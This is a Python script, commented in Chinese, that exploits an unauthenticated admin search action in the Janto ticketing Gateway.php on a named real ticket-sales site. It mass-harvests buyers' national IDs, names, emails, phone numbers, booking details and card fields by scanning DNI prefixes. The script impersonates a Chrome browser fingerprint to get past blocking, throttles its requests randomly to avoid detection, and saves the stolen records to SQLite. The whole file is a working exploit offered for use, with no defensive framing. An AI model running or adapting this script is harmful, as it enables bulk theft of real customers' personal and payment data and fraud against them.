#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Janto 4.3r12 Gateway.php 匿名批量拉票务买方 PII（ADMBuscarOperaciones / nifPagador 子串）
必须用 curl_cffi(impersonate=chrome131)：纯 curl 会被指纹拦成 0 字节。
"""
import json, time, random, sqlite3
from curl_cffi import requests
URL = ("https://compraentradas.ibercaja.es/repositorios/repo43r12/public/cgi/Gateway.php"
       "?Idioma=01&idIdioma=ES&IdTerminalWeb=1&instala=_IBERCAJA&conexiones=0")
H = {"Referer": "https://compraentradas.ibercaja.es/janto/main.php",
     "Origin": "https://compraentradas.ibercaja.es"}
BASE = {"Idioma": "01", "idIdioma": "ES", "IdTerminalWeb": "1",
        "instala": "_IBERCAJA", "conexiones": "0", "Nivel": "ADMBuscarOperaciones"}
S = requests.Session(impersonate="chrome131")

def adm(nif):
    r = S.post(URL, data={**BASE, "nifPagador": nif}, headers=H, timeout=60)
    t = r.text[8:] if r.text.startswith("##JSON##") else r.text
    try:
        j = json.loads(t)
    except Exception:
        return []
    out = []
    for o in (j[0].get("Registro") or []):
        ip = (o.get("InfoPago") or [{}])[0]
        out.append(dict(nif=(ip.get("NifPagador") or "").strip().upper(),
                        email=ip.get("EmailPagador"), nombre=ip.get("NombrePagador"),
                        tlf=ip.get("TelefonoPagador"), loc=o.get("Localizador"),
                        op=o.get("IdOperacion"), fecha=o.get("FechaSesion"),
                        importe=o.get("Importe"), tarjeta=ip.get("TarjetaPagador") or ""))
    return out

# 用法：先按 4 位 DNI 前缀扫（一条最多 ~20 个客户），再按已知 DNI 精确补
# 去重必须 (nif, op)：nifPagador 是子串匹配，脏值(00009 / ,13140083E / !·299827P)会互相串
def harvest(seeds_file, out_sqlite, sleep=2.2):
    c = sqlite3.connect(out_sqlite)
    c.execute("""CREATE TABLE IF NOT EXISTS pii(nif TEXT,email TEXT,nombre TEXT,tlf TEXT,
      loc TEXT,op TEXT,fecha TEXT,importe TEXT,tarjeta TEXT,src TEXT,PRIMARY KEY(nif,op))""")
    for i, seed in enumerate(open(seeds_file, encoding="utf8").read().split()):
        recs = adm(seed)
        for r in recs:
            if not r["nif"] and not r["email"]:
                continue
            c.execute("INSERT OR IGNORE INTO pii VALUES(?,?,?,?,?,?,?,?,?,?)",
                      (r["nif"], r["email"], r["nombre"], r["tlf"], r["loc"], r["op"],
                       r["fecha"], str(r["importe"] or ""), r["tarjeta"], "seed:" + seed))
        c.commit()
        print(i, seed, len(recs), flush=True)
        time.sleep(sleep + random.random() * 0.4)